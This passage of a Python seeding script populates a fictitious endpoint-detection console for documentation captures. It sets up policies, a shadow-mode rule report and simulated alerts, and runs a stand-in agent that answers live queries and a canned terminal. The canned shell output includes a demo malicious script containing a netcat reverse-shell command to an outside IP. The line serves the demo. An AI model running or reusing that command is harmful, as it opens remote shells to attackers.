    items = ok(admin.get("/api/policies"), "policies")["items"]
    base = next(p for p in items if p["type"] == "threat_protection" and p["device_type"] == "server")
    detail = ok(admin.get(f"/api/policies/{base['id']}"), "policy")
    current = next(v for v in detail["versions"] if v["version"] == detail["published_version"])
    content = json.loads(json.dumps(current["content"]))
    rule_id, version, _ = L2_RULE
    content["behavior"] = {
        "v": 2,
        "mode": "shadow",
        "disabled_rules": [],
        "rules": {rule_id: {"mode": "alert", "version": version}},
    }
    publish(admin, base["id"], content, "Motor comportamental em sombra; OEDR-BHV-0002 v2 promovida a alerta")
    body = {
        "name": "Piloto — servidores de homologação",
        "type": "threat_protection",
        "device_type": "server",
        "description": "Valida regras e versões novas antes do resto da frota.",
        "clone_from": base["id"],
    }
    pilot_id = ok(admin.post("/api/policies", body), "pilot policy")["id"]
    homolog = [
        d["id"] for d in ok(admin.get("/api/devices"), "devices")["items"] if d["hostname"].startswith("homolog-")
    ]
    targets = {"targets": [{"type": "device", "value": d} for d in homolog]}
    ok(admin.put(f"/api/policies/{pilot_id}/targets", targets), "pilot targets")
    pilot = ok(admin.get(f"/api/policies/{pilot_id}"), "pilot")
    draft = json.loads(json.dumps(pilot["versions"][-1]["content"]))
    # Weaker than the recommended (machine learning on in audit is fine; isolation on detection is not recommended).
    draft["flags"]["isolation.auto_enabled"] = True
    draft["antimalware"]["scheduled"]["enabled"] = True
    publish(admin, pilot_id, draft, "Piloto: isolamento automático e varredura agendada")
    return {"threat_policy": base["id"], "pilot_policy": pilot_id}


def shadow_report() -> dict[str, Any]:
    """A ``sombra.json`` as the agent repository's ci/eficacia/sombra/medir.py writes it (format 1), fictitious."""
    end = datetime.now(UTC).replace(hour=0, minute=0, second=0, microsecond=0)
    start = end - timedelta(days=7)

    def rule(
        key: str,
        eligible: bool,
        obs: int,
        hosts: dict[str, int],
        top: list[tuple[str, int]],
        tech: str,
        reasons: list[str],
    ) -> dict[str, Any]:
        rid, version, title = SHADOW_RULES[key] if key in SHADOW_RULES else EXTRA_RULES[key]
        host_days = 77.0
        return {
            "id": rid,
            "titulo": title,
            "versao_pacote": version,
            "status": "experimental",
            "gravidade": "high",
            "confianca": "medium",
            "tecnicas": [tech],
            "observacoes": obs,
            "hosts_distintos": len(hosts),
            "obs_por_host_dia": round(obs / host_days, 4),
            "por_dia": {(end - timedelta(days=2)).strftime("%Y-%m-%d"): obs} if obs else {},
            "por_host": hosts,
            "versao_observada": version if obs else None,
            "processos_top": [{"processo": p, "observacoes": n} for p, n in top],
            "processos_amostra": False,
            "laboratorio": {"executados": 3, "detectados": 3, "taxa": 1.0, "execucoes": ["lab-2026-11-12"]},
            "revisao": {
                "versao": version,
                "revisor": "equipe de detecção",
                "data": start.strftime("%Y-%m-%d"),
                "nota": "conferida no laboratório",
            },
            "ja_promovida": False,
            "promocao": {"elegivel": eligible, "motivos_recusa": reasons},
        }

    rules = [
        rule("0007", True, 1, {"app-01": 1}, [("/tmp/kworkerd", 1)], "T1105", []),
        rule("0014", True, 0, {}, [], "T1552.004", []),
        rule(
            "0005",
            False,
            3,
            {"web-02": 2, "app-01": 1},
            [("/usr/bin/crontab", 3)],
            "T1053.003",
            ["observações/host/dia 0.0390 > 0.02"],
        ),
        rule(
            "0011",
            False,
            21,
            {"db-01": 14, "bastion-01": 7},
            [("/usr/local/bin/backup.sh", 21)],
            "T1485",
            ["observações/host/dia 0.2727 > 0.02"],
        ),
    ]
    eligible = [r for r in rules if r["promocao"]["elegivel"]]
    return {
        "formato": 1,
        "tipo": "medicao-sombra",
        "plataforma": "linux",
        "janela": {
            "desde": start.strftime("%Y-%m-%dT%H:%M:%SZ"),
            "ate": end.strftime("%Y-%m-%dT%H:%M:%SZ"),
            "dias": 7.0,
        },
        "pacote_referencia": SHADOW_PACK,
        "dados_completos": True,
        "dias": [],
        "hosts": {
            "selecionados": 11,
            "saudaveis_em_sombra": 11,
            "host_dias": 77.0,
            "lista": [{"host": h[0]} for h in HOSTS],
        },
        "regras": rules,
        "nunca_dispararam": [r["id"] for r in rules if r["observacoes"] == 0],
        "criterios": {"formato": 1, "janela_min_dias": 7, "hosts_min": 10, "obs_por_host_dia_max": 0.02},
        "recusas_globais": [],
        "promovidas_na_proposta": [r["id"] for r in eligible],
        "proposta": {
            "v": 2,
            "mode": "shadow",
            "disabled_rules": [],
            "rules": {r["id"]: {"mode": "alert", "version": r["versao_pacote"]} for r in eligible},
        },
        "limitacoes": ["o <behavior/> é o do último status de cada host"],
    }


EXTRA_RULES = {"0014": ("OEDR-BHV-0014", 1, "Leitura de chave SSH de outro usuário")}


def seed_alerts(agents: dict[str, Agent]) -> None:
    now = int(time.time())
    other_alerts(agents, now)
    shadow_observations(agents, now)
    ransomware(agents["files-01"], now - 2400)
    reverse_shell(agents["web-01"], now - 1500)
    behavioral_l2(agents["app-01"], now - 600)


# ------------------------------------------------------------------------------------- stand-in agent (capture)

# What each host "runs", for Live Discover answers: (port, protocol, address, process name, path, uid).
SERVICES = {
    "web": [
        (22, 6, "0.0.0.0", "sshd", "/usr/sbin/sshd", 0),
        (80, 6, "0.0.0.0", "nginx", "/usr/sbin/nginx", 0),
        (443, 6, "0.0.0.0", "nginx", "/usr/sbin/nginx", 0),
    ],
    "app": [
        (22, 6, "0.0.0.0", "sshd", "/usr/sbin/sshd", 0),
        (9000, 6, "127.0.0.1", "php-fpm", "/usr/sbin/php-fpm", 0),
        (8080, 6, "0.0.0.0", "java", "/usr/lib/jvm/java-17/bin/java", 994),
    ],
    "db": [
        (22, 6, "0.0.0.0", "sshd", "/usr/sbin/sshd", 0),
        (5432, 6, "10.0.2.21", "postgres", "/usr/lib/postgresql/16/bin/postgres", 105),
    ],
    "files": [(22, 6, "0.0.0.0", "sshd", "/usr/sbin/sshd", 0), (445, 6, "0.0.0.0", "smbd", "/usr/sbin/smbd", 0)],
    "bastion": [(22, 6, "0.0.0.0", "sshd", "/usr/sbin/sshd", 0)],
    "homolog": [(22, 6, "0.0.0.0", "sshd", "/usr/sbin/sshd", 0), (3000, 6, "0.0.0.0", "node", "/usr/bin/node", 1000)],
}


def select_columns(sql: str) -> list[str]:
    """The output column names of a simple SELECT (alias, else the last identifier of the expression)."""
    text = " ".join(sql.split())
    upper = text.upper()
    start = upper.index("SELECT") + 6
    depth, end = 0, len(text)
    for i in range(start, len(text)):
        ch = text[i]
        depth += ch == "("
        depth -= ch == ")"
        if depth == 0 and upper.startswith(" FROM ", i):
            end = i
            break
    parts, depth, cur = [], 0, ""
    for ch in text[start:end]:
        depth += ch == "("
        depth -= ch == ")"
        if ch == "," and depth == 0:
            parts.append(cur)
            cur = ""
        else:
            cur += ch
    parts.append(cur)
    names = []
    for part in parts:
        p = part.strip()
        if p.upper().startswith("DISTINCT "):
            p = p[9:]
        low = p.upper()
        if " AS " in low:
            names.append(p[low.rindex(" AS ") + 4 :].strip())
        else:
            names.append(p.split(".")[-1].strip())
    return names


def live_rows(host: tuple, columns: list[str]) -> list[list[str]]:
    name, _ip, os_name, kernel, arch = host[:5]
    services = SERVICES[name.split("-")[0]]
    rows = []
    for port, proto, address, proc_name, path, uid in services:
        values = {
            "port": port,
            "local_port": port,
            "listen_port": port,
            "protocol": proto,
            "family": 2,
            "address": address,
            "local_address": address,
            "name": proc_name,
            "path": path,
            "uid": uid,
            "pid": 1000 + port % 1000,
            "cmdline": path,
            "version": os_name,
            "hostname": name,
            "arch": arch,
            "kernel_version": kernel,
        }
        rows.append([str(values.get(c, "")) for c in columns])
    return rows


SHELL = {
    "id": "uid=0(root) gid=0(root) groups=0(root)",
    "whoami": "root",
    "uptime": " 08:52:11 up 41 days,  3:12,  1 user,  load average: 0.21, 0.18, 0.16",
    "ss -tlnp": (
        "State  Recv-Q Send-Q Local Address:Port Peer Address:Port Process\n"
        'LISTEN 0      511          0.0.0.0:80        0.0.0.0:*     users:(("nginx",pid=1180,fd=6))\n'
        'LISTEN 0      511          0.0.0.0:443       0.0.0.0:*     users:(("nginx",pid=1180,fd=7))\n'
        'LISTEN 0      128          0.0.0.0:22        0.0.0.0:*     users:(("sshd",pid=812,fd=3))'
    ),
    "ls -la /tmp": (
        "total 16\n"
        "drwxrwxrwt 10 root   root   4096 Nov 19 08:41 .\n"
        "drwxr-xr-x 19 root   root   4096 Oct  8 10:02 ..\n"
        "-rw-r--r--  1 deploy deploy  412 Nov 19 08:20 .upd.sh"
    ),
    "cat /tmp/.upd.sh | head -3": "#!/bin/sh\n# atualizador\nnc 198.51.100.23 4444 -e /bin/sh",
}


def terminal_session(url: str, ca: Path, payload: dict[str, Any], hostname: str) -> None:
    """The agent's reverse terminal, with a canned shell: dials the relay through nginx's agent port."""
    from websockets.sync.client import connect

    sid = payload["relayUrl"].rsplit("/", 1)[-1]
    ctx = ssl.create_default_context(cafile=str(ca))
    prompt = f"root@{hostname}:~# ".encode()
    with connect(f"{url.replace('https://', 'wss://')}/terminal/agent/{sid}", ssl=ctx) as ws:
        ws.send(json.dumps({"type": "auth", "token": payload["token"]}))
        if not json.loads(ws.recv(timeout=10)).get("ok"):
            return
        ws.send(b"\x01" + prompt)
        line = b""
        for msg in ws:
            if not isinstance(msg, bytes) or not msg or msg[0] != 0x00:
                continue
            for byte in msg[1:]:
                ch = bytes([byte])
                if ch in (b"\r", b"\n"):
                    cmd = line.decode(errors="replace").strip()
                    line = b""
                    out = SHELL.get(cmd, f"bash: {cmd.split()[0]}: command not found" if cmd else "")
                    if cmd == "hostname":
                        out = hostname
                    text = "\r\n" + (out.replace("\n", "\r\n") + "\r\n" if out else "")
                    ws.send(b"\x01" + text.encode() + prompt)
                elif ch in (b"\x7f", b"\x08"):
                    if line:
                        line = line[:-1]
                        ws.send(b"\x01\x08 \x08")
                else:
                    line += ch
                    ws.send(b"\x01" + ch)


def stand_in(agents: dict[str, Agent], url: str, ca: Path, seconds: int) -> None:
    """Keep the fleet online and answer LiveQuery and LiveTerminal until killed (or ``seconds``)."""
    import threading

    end = time.monotonic() + seconds
    last_status = 0.0
    while time.monotonic() < end:
        if time.monotonic() - last_status > 30:
            for a in agents.values():
                a.status(f"<behavior {BEHAVIOR_STATUS.format(pack=SHADOW_PACK, obs=7)}/>")
            last_status = time.monotonic()
        for name, a in agents.items():
            for cmd in a.poll():
                envelope = cmd["payload"]
                inner = envelope.get("payload") or {}
                if cmd["app"] == "LiveQuery":
                    a.ack(cmd["id"])
                    columns = select_columns(inner["sql"])
                    rows = live_rows(a.host, columns)
                    now = int(time.time())
                    data = {
                        "type": "sensor.response.liveQuery",
                        "queryMeta": {"queryId": inner.get("queryId"), "rowCount": len(rows)},
                        "columns": [{"name": c, "type": "TEXT"} for c in columns],
                        "rows": rows,
                    }
                    a.feed(
                        [
                            row(
                                "action_result",
                                now,
                                command_id=cmd["id"],
                                action_id=cmd["id"],
                                status="success",
                                reason="",
                                message=f"{len(rows)} linha(s)",
                                started_at=now,
                                finished_at=now,
                                from_cache="false",
                                data=json.dumps(data),
                                data_truncated="false",
                            )
                        ]
                    )
                    a.ack(cmd["id"], "succeeded")
                elif cmd["app"] == "LiveTerminal":
                    a.ack(cmd["id"])
                    threading.Thread(target=terminal_session, args=(url, ca, inner, name), daemon=True).start()
        time.sleep(2)


def assign_rings(admin: Console) -> None:
    ok(admin.patch_json("/api/updates/rings/geral", {"is_default": True}), "default ring")
    # The built-in default ring ("broad") is replaced by "geral": three rings, like the documentation describes.
    ok(admin.http.delete("/api/updates/rings/broad", headers=admin._h()), "remove ring broad")
    devices = ok(admin.get("/api/devices"), "devices")["items"]
    for ring in ("piloto", "geral", "criticos"):
        wanted = {h[0] for h in HOSTS if h[7] == ring}
        ids = [d["id"] for d in devices if d["hostname"] in wanted]
        ok(admin.put("/api/updates/rings/devices", {"device_ids": ids, "ring": ring}), f"devices of {ring}")


def seed(args: argparse.Namespace) -> None:
    ca = args.work / "pki" / "ca.crt"
    admin = Console(args.console, ca)
    password = new_password()
    # First login of admin@suaempresa: the one-time password is changed and the authenticator enrolled.
    admin.login(ADMIN, (args.work / "bootstrap.password").read_text().strip(), new_password=password)
    ok(admin.post("/api/platform/keys/backup-ack", {"env_offline": True, "dr_backup": True}), "keys backup ack")
    setup_platform(admin, args.work)
    agents = enroll_fleet(admin, args)
    assign_rings(admin)
    ids = seed_policies(admin)
    seed_alerts(agents)
    for a in agents.values():  # the policies changed: report the new revision as applied
        a.status(f"<behavior {BEHAVIOR_STATUS.format(pack=SHADOW_PACK, obs=7)}/>")
    report = args.work / "sombra.json"
    report.write_text(json.dumps(shadow_report(), indent=1, ensure_ascii=False) + "\n")
    # A user who has never signed in: the capture shows the first-access screens (password change, MFA enrolment).
    newcomer = ok(
        admin.post("/api/users", {"username": "bruno", "role": "analyst", "full_name": "Bruno Lima"}), "user bruno"
    )
    alerts = {}
    for _ in range(30):  # alerts are created right after the batches are durable
        alerts = {a["hostname"]: a["id"] for a in ok(admin.get("/api/alerts"), "alerts")["items"]}
        if len(alerts) >= 5:
            break
        time.sleep(2)
    state = {
        "admin_username": ADMIN,
        "admin_password": password,
        "admin_mfa_secret": admin.mfa_secret,
        "admin_last_step": admin._last_step,
        "newcomer_username": newcomer["user"]["username"],
        "newcomer_password": newcomer["temporary_password"],
        "newcomer_new_password": new_password(),
        "devices": {name: a.dev["device_id"] for name, a in agents.items()},
        "alerts": alerts,
        "sombra": str(report),
        **ids,
    }
    _private(args.work / "docs-state.json", json.dumps(state, indent=1).encode())
    # The stand-in agent (another process) needs the device sessions; they stay in the 0700 work dir.
    _private(args.work / "docs-agents.json", json.dumps({n: a.dev for n, a in agents.items()}).encode())
    print(f"docs seed: {len(agents)} devices, {len(alerts)} alerts, policies, rings, license")


def main() -> int:
    p = argparse.ArgumentParser()
    p.add_argument("command", choices=["keys", "seed", "agent"])
    p.add_argument("--work", type=Path, required=True)
    p.add_argument("--console", default="")
    p.add_argument("--agent", default="")
    p.add_argument("--seconds", type=int, default=3600)
    args = p.parse_args()
    if args.command == "keys":
        keys(args.work)
    elif args.command == "seed":
        seed(args)
    else:
        devs = json.loads((args.work / "docs-agents.json").read_text())
        ca = args.work / "pki" / "ca.crt"
        agents = {h[0]: Agent(args.agent, ca, devs[h[0]], h) for h in HOSTS}
        stand_in(agents, args.agent, ca, args.seconds)
    return 0


if __name__ == "__main__":
    sys.exit(main())
